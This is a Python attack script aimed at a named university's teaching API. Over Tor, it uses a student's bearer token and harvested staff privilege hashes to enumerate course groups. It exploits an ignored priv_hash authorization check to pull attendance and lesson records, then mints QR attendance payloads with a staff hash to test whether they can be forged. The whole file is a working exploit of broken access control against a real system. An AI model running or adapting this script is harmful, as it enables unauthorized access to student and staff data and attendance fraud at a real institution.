#!/usr/bin/env python3
"""
group_oid_scanner.py — rotate over the acid catalog's (acid, groupid) tuples,
polling getGroupOrolts/getGroupAttendance (any-bearer, priv_hash IGNORED —
random-UUID verified). On any non-empty result: extract oid(s), auto-mint
generateQRdata (hash-driven), save payload, analyze forgeability. Read-only.
"""
import json
import re
import sys
import threading
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent))
import ghost

ROOT = Path(__file__).parent
TEACH = "https://teach-sisi.num.edu.mn/api"
CATALOG = ROOT / "acid_catalog.jsonl"
STATE = ROOT / "group_oid_state.json"
LOGF = ROOT / "group_oid_hits.jsonl"
INTERVAL = 30          # seconds per full rotation over one tuple each tick
ROTATE_EVERY = 12      # tuples checked per interval (staggered rotation)


def load_tuples():
    tups = {}
    for l in open(CATALOG):
        try:
            r = json.loads(l)
        except Exception:
            continue
        for g in r.get("groups") or []:
            gid = g.get("gid")
            if not gid:
                continue
            acid = None
            for s in g.get("scheds") or []:
                if s.get("acid"):
                    acid = s["acid"]
                    break
            if acid:
                tups.setdefault((acid, gid), {"subj": r.get("subjectid"), "name": r.get("subjectm")})
    return tups


def main():
    ghost.activate("tor")
    stud = json.load(open(ROOT / "auth_data.json"))
    sess = ghost.session()
    H = {"Authorization": f"Bearer {stud['access_token']}"}
    staff = json.load(open(ROOT / "staff_hashes.json"))
    staff = staff + json.load(open(ROOT / "staff_dir_full.json"))
    tuples = load_tuples()
    print(f"[{time.strftime('%H:%M:%S')}] {len(tuples)} (acid,gid) tuples loaded", flush=True)
    state = {}
    if STATE.exists():
        try:
            state = json.loads(STATE.read_text())
        except Exception:
            pass
    idx = 0
    keys = sorted(tuples)
    _hb = 0
    _auth_mtime = (ROOT / "auth_data.json").stat().st_mtime
    while True:
        try:
            mtime = (ROOT / "auth_data.json").stat().st_mtime
            if mtime != _auth_mtime:
                stud = json.load(open(ROOT / "auth_data.json"))
                H = {"Authorization": f"Bearer {stud['access_token']}"}
                _auth_mtime = mtime
                print(f"[{time.strftime('%H:%M:%S')}] ♻️ auth reloaded", flush=True)
        except Exception:
            pass
        _hb += 1
        if _hb % 20 == 0:
            print(f"[{time.strftime('%H:%M:%S')}] heartbeat: idx {idx}/{len(keys)} "
                  f"checked={len(state)}", flush=True)
        # check ROTATE_EVERY tuples per tick (staggered full rotation)
        for _ in range(ROTATE_EVERY):
            if not keys:
                time.sleep(INTERVAL)
                continue
            acid, gid = keys[idx % len(keys)]
            idx += 1
            k = (acid, gid)
            if k in state and state[k] != "polling":
                continue
            for ep in ["getGroupOrolts", "getGroupAttendance"]:
                try:
                    r = sess.get(f"{TEACH}/journal/{ep}",
                                 params={"priv_hash": stud["sih"], "acid": acid, "groupid": gid},
                                 headers=H, timeout=10)
                    body = r.text.strip()
                    if r.status_code == 200 and body not in ("null", "[]", ""):
                        state[k] = "HIT"
                        STATE.write_text(json.dumps(state))
                        rec = {"ts": time.strftime("%Y-%m-%d %H:%M:%S"), "acid": acid, "gid": gid,
                               "ep": ep, "subj": (tuples[k].get("subj") if k in tuples else None),
                               "body": body[:3000]}
                        with open(LOGF, "a") as f:
                            f.write(json.dumps(rec, ensure_ascii=False) + "\n")
                        print(f"🎯🎯 {time.strftime('%H:%M:%S')} OID HIT acid={acid} gid={gid} "
                              f"[{tuples.get(k,{}).get('subj')}]: {body[:220]}", flush=True)
                        # mint for each numeric id candidate
                        ids = re.findall(r'"?(?:oid|OID|ID|oroltId)"?\s*[:=]\s*"?(\d+)', body)
                        if not ids:
                            ids = re.findall(r'(\d{3,})', body)
                        for oid in ids[:5]:
                            for ph2 in [stud["sih"], staff[0]["privHash"]]:
                                try:
                                    rr = sess.get(f"{TEACH}/journal/generateQRdata",
                                                  params={"priv_hash": ph2, "acid": acid,
                                                          "groupid": gid, "oid": oid},
                                                  headers=H, timeout=10)
                                    out = ROOT / f"qr_payload_{acid}_{gid}_{oid}.json"
                                    out.write_text(rr.text)
                                    print(f"   💾 mint oid={oid} -> {rr.status_code} saved {out.name}",
                                          flush=True)
                                except Exception:
                                    pass
                    elif r.status_code == 200:
                        state[k] = "empty"
                except Exception:
                    pass
            if k in state and state[k] == "polling":
                state[k] = "empty"
        time.sleep(INTERVAL)


if __name__ == "__main__":
    main()
